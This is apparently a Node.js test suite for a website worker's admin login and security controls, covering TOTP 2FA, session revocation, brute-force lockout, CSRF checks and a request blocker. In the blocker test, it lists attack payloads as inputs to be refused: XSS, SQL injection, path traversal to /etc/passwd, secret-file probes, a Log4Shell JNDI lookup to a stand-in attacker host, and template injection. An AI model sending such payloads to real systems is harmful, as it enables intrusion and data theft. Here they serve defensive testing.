import assert from "node:assert/strict";
import test from "node:test";
import crypto from "node:crypto";
import { DatabaseSync } from "node:sqlite";
import { readFileSync } from "node:fs";

async function loadWorker() {
  const workerUrl = new URL("../dist/server/index.js", import.meta.url);
  workerUrl.searchParams.set("sec", `${process.pid}-${Date.now()}-${Math.random()}`);
  const { default: worker } = await import(workerUrl.href);
  return worker;
}

function makePbkdf2Hash(secret, iterations = 100_000) {
  const salt = crypto.randomBytes(16);
  const derived = crypto.pbkdf2Sync(secret, salt, iterations, 32, "sha256");
  return `pbkdf2_sha256$${iterations}$${salt.toString("hex")}$${derived.toString("hex")}`;
}

function base32ToBuffer(base32) {
  const alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567";
  const cleaned = base32.toUpperCase().replace(/[^A-Z2-7]/g, "");
  let bits = 0;
  let value = 0;
  const out = [];
  for (const ch of cleaned) {
    value = (value << 5) | alphabet.indexOf(ch);
    bits += 5;
    if (bits >= 8) {
      out.push((value >>> (bits - 8)) & 255);
      bits -= 8;
    }
  }
  return Buffer.from(out);
}

function computeTotp(base32Secret, stepOffset = 0) {
  const key = base32ToBuffer(base32Secret);
  const counter = Math.floor(Date.now() / 1000 / 30) + stepOffset;
  const msg = Buffer.alloc(8);
  msg.writeUInt32BE(counter, 4);
  const mac = crypto.createHmac("sha1", key).update(msg).digest();
  const offset = mac[mac.length - 1] & 0x0f;
  const bin =
    ((mac[offset] & 0x7f) << 24) |
    ((mac[offset + 1] & 0xff) << 16) |
    ((mac[offset + 2] & 0xff) << 8) |
    (mac[offset + 3] & 0xff);
  return String(bin % 1_000_000).padStart(6, "0");
}

const TEST_PASS = "Strong-Test-Pass-2026!";
const TEST_PASS_PBKDF2 = makePbkdf2Hash(TEST_PASS, 100_000);
const TEST_TOTP_SECRET = "JBSWY3DPEHPK3PXPJBSWY3DPEHPK3PXP";

function createTestEnv(overrides = {}) {
  return {
    ASSETS: { fetch: async () => new Response("Not found", { status: 404 }) },
    INTERNAL_SYNC_TOKEN: "sync-secret-token-for-unit-test",
    ADMIN_USERNAME: "owner",
    ADMIN_PASSWORD_HASH: TEST_PASS_PBKDF2,
    ADMIN_SESSION_SECRET: "session-secret-key-at-least-32-chars-long",
    ANALYTICS_DAILY_SALT_SECRET: "daily-salt-secret-for-unit-test",
    SECURITY_BLOCK_SECRET: "dedicated-security-block-secret-32-chars",
    ...overrides,
  };
}

const dummyCtx = { waitUntil() {}, passThroughOnException() {} };

function localDb(context) {
  const db = new DatabaseSync(":memory:");
  for (const migration of ["0000_big_tempest.sql", "0001_reviewed_services.sql", "0004_auth_hardening.sql"]) {
    db.exec(readFileSync(new URL("../drizzle/" + migration, import.meta.url), "utf8"));
  }
  context.after(() => db.close());
  function prepare(sql, parameters = []) {
    const inputs = new Map();
    const query = sql.replace(/\?(\d+)/g, (_, position) => {
      inputs.set("$p" + position, parameters[Number(position) - 1]);
      return "$p" + position;
    });
    const input = inputs.size ? [Object.fromEntries(inputs)] : parameters;
    return {
      bind: (...values) => prepare(sql, values),
      all: async () => ({ results: db.prepare(query).all(...input) }),
      first: async () => db.prepare(query).get(...input) ?? null,
      run: async () => ({ meta: { changes: Number(db.prepare(query).run(...input).changes) } }),
    };
  }
  return {
    prepare,
    async batch(statements) {
      db.exec("BEGIN");
      try {
        const results = [];
        for (const statement of statements) results.push(await statement.run());
        db.exec("COMMIT");
        return results;
      } catch (error) {
        db.exec("ROLLBACK");
        throw error;
      }
    },
  };
}

const origin = "https://example.com";
const normalAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0";
function send(worker, env, path, body, headers = {}) {
  return worker.fetch(
    new Request(origin + path, {
      method: body === undefined ? "GET" : "POST",
      headers: { "Content-Type": "application/json", "User-Agent": normalAgent, Origin: origin, ...headers },
      body: body === undefined ? undefined : JSON.stringify(body),
    }),
    env,
    dummyCtx,
  );
}

async function login(worker, env, totp = "") {
  const response = await send(worker, env, "/api/admin/login", { username: env.ADMIN_USERNAME, password: TEST_PASS, totp });
  assert.equal(response.status, 200);
  return { Cookie: response.headers.get("set-cookie").split(";")[0] };
}

test("未登录访客无法读取任何管理员接口，且登录页使用随机 CSP Nonce（零 unsafe-inline）", async () => {
  const worker = await loadWorker();
  const env = createTestEnv({ ADMIN_TOTP_SECRET: TEST_TOTP_SECRET, ADMIN_REQUIRE_TOTP: "true" });

  for (const path of ["/api/admin/stats", "/api/admin/security", "/api/admin/audit"]) {
    const res = await worker.fetch(new Request(`https://example.com${path}`), env, dummyCtx);
    assert.equal(res.status, 401, `${path} 未登录必须返回 401`);
    assert.match(res.headers.get("cache-control") || "", /no-store/i);
    assert.match(res.headers.get("x-robots-tag") || "", /noindex/i);
    assert.equal(res.headers.get("referrer-policy"), "no-referrer");
    assert.equal(res.headers.get("cross-origin-opener-policy"), "same-origin");
    assert.equal(res.headers.get("cross-origin-resource-policy"), "same-origin");
    assert.equal(res.headers.get("x-permitted-cross-domain-policies"), "none");
  }

  const loginPage1 = await worker.fetch(new Request("https://example.com/admin"), env, dummyCtx);
  const loginPage2 = await worker.fetch(new Request("https://example.com/admin"), env, dummyCtx);
  assert.equal(loginPage1.status, 200);
  const csp1 = loginPage1.headers.get("content-security-policy") || "";
  const csp2 = loginPage2.headers.get("content-security-policy") || "";
  assert.doesNotMatch(csp1, /unsafe-inline|unsafe-eval/i, "后台 CSP 严禁 unsafe-inline/unsafe-eval");
  const nonce1 = csp1.match(/script-src 'nonce-([^']+)'/)?.[1];
  const nonce2 = csp2.match(/script-src 'nonce-([^']+)'/)?.[1];
  assert.ok(nonce1 && nonce1.length >= 16, "后台 CSP 必须签发高熵随机 nonce");
  assert.notEqual(nonce1, nonce2, "每次请求必须生成全新 CSP nonce");

  const html = await loginPage1.text();
  assert.match(html, /管理员身份验证/);
  assert.match(html, new RegExp(`<script nonce="${nonce1.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}">`));
  assert.doesNotMatch(html, /\sstyle="/i, "后台 HTML 不得含内联 style 属性");
  assert.doesNotMatch(html, /uniqueVisitorsEstimate|去重访客估算|一键解封|sync-secret-token/);
  assert.match(loginPage1.headers.get("x-robots-tag") || "", /noindex/i);
});

test("PBKDF2-SHA256 + 强制 2FA TOTP 登录、防重放、恢复码、__Host- Cookie 与服务端会话吊销", async (context) => {
  const worker = await loadWorker();
  const db = localDb(context);
  const recoveryCode = "AB12-CD34-EF56";
  await db
    .prepare("INSERT INTO admin_recovery_codes (code_hash, created_at) VALUES (?1, ?2)")
    .bind(makePbkdf2Hash("AB12CD34EF56", 100_000), new Date().toISOString())
    .run();

  const env = createTestEnv({
    DB: db,
    ADMIN_TOTP_SECRET: TEST_TOTP_SECRET,
    ADMIN_REQUIRE_TOTP: "true",
  });

  // Missing or wrong TOTP rejected
  assert.equal((await send(worker, env, "/api/admin/login", { username: "owner", password: TEST_PASS, totp: "000000" })).status, 401);

  // Valid password + TOTP succeeds and sets __Host-dtg_admin_session
  const liveCode = computeTotp(TEST_TOTP_SECRET, 0);
  const okLogin = await send(worker, env, "/api/admin/login", { username: "owner", password: TEST_PASS, totp: liveCode });
  assert.equal(okLogin.status, 200);
  const setCookie = okLogin.headers.get("set-cookie") || "";
  assert.match(setCookie, /^__Host-dtg_admin_session=/);
  assert.match(setCookie, /HttpOnly/i);
  assert.match(setCookie, /Secure/i);
  assert.match(setCookie, /SameSite=Strict/i);
  const cookiePair = setCookie.split(";")[0];

  // Unprefixed legacy cookie name MUST be rejected over HTTPS
  const spoofedCookie = cookiePair.replace("__Host-dtg_admin_session=", "dtg_admin_session=");
  const spoofRes = await worker.fetch(
    new Request("https://example.com/api/admin/stats?days=7", { headers: { Cookie: spoofedCookie } }),
    env,
    dummyCtx,
  );
  assert.equal(spoofRes.status, 401, "HTTPS 下必须拒绝非 __Host- 前缀 Cookie");

  // Replaying the exact same TOTP code in the same 30s window MUST fail (anti-replay)
  const replayLogin = await send(worker, env, "/api/admin/login", { username: "owner", password: TEST_PASS, totp: liveCode });
  assert.equal(replayLogin.status, 401, "同一 30 秒窗口的 TOTP 码不可重放");

  // Authenticated dashboard works & uses strict CSP nonce without inline styles
  const dashRes = await worker.fetch(
    new Request("https://example.com/admin", { headers: { Cookie: cookiePair } }),
    env,
    dummyCtx,
  );
  assert.equal(dashRes.status, 200);
  assert.doesNotMatch(dashRes.headers.get("content-security-policy") || "", /unsafe-inline/i);
  const dashHtml = await dashRes.text();
  assert.match(dashHtml, /管理员私有控制台/);
  assert.match(dashHtml, /吊销全部会话/);
  assert.doesNotMatch(dashHtml, /\sstyle="/i);

  // Server-side logout revokes that session immediately even if cookie is replayed
  const logoutRes = await send(worker, env, "/api/admin/logout", {}, { Cookie: cookiePair });
  assert.equal(logoutRes.status, 200);
  const afterLogout = await worker.fetch(
    new Request("https://example.com/api/admin/stats?days=7", { headers: { Cookie: cookiePair } }),
    env,
    dummyCtx,
  );
  assert.equal(afterLogout.status, 401, "退出登录后旧 Cookie 必须在服务端立即失效");

  // One-time recovery code succeeds once and fails on second use
  const recLogin1 = await send(worker, env, "/api/admin/login", { username: "owner", password: TEST_PASS, totp: recoveryCode });
  assert.equal(recLogin1.status, 200, "有效一次性恢复码应允许登录");
  const recCookie = recLogin1.headers.get("set-cookie").split(";")[0];
  const recLogin2 = await send(worker, env, "/api/admin/login", { username: "owner", password: TEST_PASS, totp: recoveryCode });
  assert.equal(recLogin2.status, 401, "一次性恢复码使用后必须作废");

  // Revoke-all invalidates all existing sessions server-side
  const revokeAll = await send(worker, env, "/api/admin/logout-all", {}, { Cookie: recCookie });
  assert.equal(revokeAll.status, 200);
  const afterRevokeAll = await worker.fetch(
    new Request("https://example.com/api/admin/audit", { headers: { Cookie: recCookie } }),
    env,
    dummyCtx,
  );
  assert.equal(afterRevokeAll.status, 401, "吊销全部会话后旧会话必须全部失效");
});

test("D1 全局防爆破锁定（跨实例生效）+ CSRF 与 Content-Type 严格校验", async (context) => {
  const worker1 = await loadWorker();
  const worker2 = await loadWorker();
  const db = localDb(context);
  const env = createTestEnv({ DB: db });
  const attackerIp = { "CF-Connecting-IP": "198.51.100.44" };

  // Missing Origin/Referer rejected with 403
  const noOrigin = await worker1.fetch(
    new Request("https://example.com/api/admin/login", {
      method: "POST",
      headers: { "Content-Type": "application/json", "User-Agent": normalAgent },
      body: JSON.stringify({ username: "owner", password: "bad" }),
    }),
    env,
    dummyCtx,
  );
  assert.equal(noOrigin.status, 403);

  // Wrong Content-Type rejected with 415
  const badCt = await worker1.fetch(
    new Request("https://example.com/api/admin/login", {
      method: "POST",
      headers: { "Content-Type": "text/plain", Origin: origin, "User-Agent": normalAgent },
      body: "username=owner",
    }),
    env,
    dummyCtx,
  );
  assert.equal(badCt.status, 415);

  // 5 failed attempts trigger D1 global lockout enforced even by a fresh Worker isolate
  for (let i = 0; i < 5; i += 1) {
    const res = await send(worker1, env, "/api/admin/login", { username: "owner", password: `wrong-${i}` }, attackerIp);
    assert.equal(res.status, 401);
  }
  const lockedOnFreshIsolate = await send(worker2, env, "/api/admin/login", { username: "owner", password: TEST_PASS }, attackerIp);
  assert.equal(lockedOnFreshIsolate.status, 429, "跨实例也必须命中 D1 全局防爆破锁定");
  assert.ok(Number(lockedOnFreshIsolate.headers.get("retry-after")) > 0);
});

test("高置信度扫描与攻击载荷单次 403 拦截，异常方法与超长 URI 拒绝，正常浏览绝不误封", async () => {
  const worker = await loadWorker();
  const env = createTestEnv();

  const maliciousUrls = [
    "https://example.com/.env",
    "https://example.com/.env.local",
    "https://example.com/wp-login.php",
    "https://example.com/wp-includes/wlwmanifest.xml",
    "https://example.com/.git/config",
    "https://example.com/search?q=<script>alert(1)</script>",
    "https://example.com/nodes?id=1%20UNION%20SELECT%201,2,3",
    "https://example.com/..%2f..%2fetc/passwd",
    "https://example.com/nodes?q=${jndi:ldap://evil.example/a}",
    "https://example.com/search?q={{''.__class__.__mro__}}",
  ];
  for (const url of maliciousUrls) {
    const res = await worker.fetch(new Request(url), env, dummyCtx);
    assert.equal(res.status, 403, `${url} 应单次高置信度拦截`);
    assert.ok(res.headers.get("x-dtg-block-rule"), `${url} 应返回命中规则编号`);
    const body = await res.text();
    assert.match(body, /反馈申诉/);
  }

  // Disallowed HTTP method & oversized URI
  assert.equal((await worker.fetch(new Request("https://example.com/nodes", { method: "DELETE" }), env, dummyCtx)).status, 405);
  assert.equal((await worker.fetch(new Request(`https://example.com/search?q=${"a".repeat(2100)}`), env, dummyCtx)).status, 414);

  const internalRes = await worker.fetch(
    new Request("https://example.com/.env", { headers: { "X-DTG-Sync-Token": env.INTERNAL_SYNC_TOKEN } }),
    env,
    dummyCtx,
  );
  assert.equal(internalRes.status, 403);

  for (const path of ["/", "/nodes", "/subscriptions", "/downloads", "/speedtest", "/resources", "/oracle", "/benchmarks"]) {
    const res = await worker.fetch(
      new Request(`https://example.com${path}`, {
        headers: {
          Accept: "text/html",
          Referer: "https://github.com/alsolisa/alsolisa.github.io",
          "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0",
        },
      }),
      env,
      dummyCtx,
    );
    assert.equal(res.status, 200, `正常页面 ${path} 绝不能被误封`);
    assert.equal(res.headers.get("x-content-type-options"), "nosniff");
    assert.equal(res.headers.get("x-frame-options"), "DENY");
  }

  const typoRes = await worker.fetch(new Request("https://example.com/some-typo-page-xyz", { headers: { Accept: "text/html" } }), env, dummyCtx);
  assert.equal(typoRes.status, 404, "普通输错路径应返回 404 而不是 403 封禁");
});

test("高置信度事件触发临时封禁，另一个来源可浏览，解封后同来源恢复", async (context) => {
  const worker = await loadWorker();
  const env = { ...createTestEnv(), DB: localDb(context) };
  const first = { "CF-Connecting-IP": "192.0.2.11" };
  const second = { "CF-Connecting-IP": "192.0.2.12" };
  assert.equal((await send(worker, env, "/.env", undefined, first)).status, 403);
  assert.equal((await send(worker, env, "/nodes", undefined, first)).status, 403);
  assert.equal((await send(worker, env, "/nodes", undefined, second)).status, 200);
  const auth = await login(worker, env);
  const state = await (await send(worker, env, "/api/admin/security", undefined, auth)).json();
  assert.equal(state.blocks[0].is_active, 1);
  assert.equal((await send(worker, env, "/api/admin/security", { action: "unblock", id: state.blocks[0].id }, auth)).status, 200);
  assert.equal((await send(worker, env, "/nodes", undefined, first)).status, 200);
});

test("匿名统计入库后可核对趋势、出入口、停留与主动互动", async (context) => {
  const worker = await loadWorker();
  const env = { ...createTestEnv(), DB: localDb(context) };
  const visitorId = crypto.randomUUID();
  const sessionId = crypto.randomUUID();
  const base = { visitorId, sessionId };
  for (const event of [
    { event: "page_view", path: "/nodes" },
    { event: "active_time", path: "/nodes", activeSeconds: 24 },
    { event: "page_view", path: "/benchmarks" },
    { event: "ranking_expand", path: "/benchmarks", targetRef: "top20" },
  ]) {
    assert.equal((await send(worker, env, "/api/t", { ...base, ...event })).status, 204);
  }
  const auth = await login(worker, env);
  const report = await (await send(worker, env, "/api/admin/stats?days=1", undefined, auth)).json();
  assert.equal(report.daily[0].visitors, 1);
  assert.equal(report.overview.pageViews, 2);
  assert.equal(report.overview.medianActiveSeconds, 24);
  assert.deepEqual(report.entries, [{ name: "/nodes", count: 1 }]);
  assert.deepEqual(report.exits, [{ name: "/benchmarks", count: 1 }]);
  assert.deepEqual(report.interactions, [{ name: "ranking_expand", count: 1 }]);
  const raw = await env.DB.prepare("SELECT daily_visitor_hash, session_id, target_ref FROM analytics_events WHERE event_type = 'ranking_expand'").first();
  assert.notEqual(raw.daily_visitor_hash, visitorId);
  assert.notEqual(raw.session_id, sessionId);
  assert.equal(raw.target_ref, null);
});
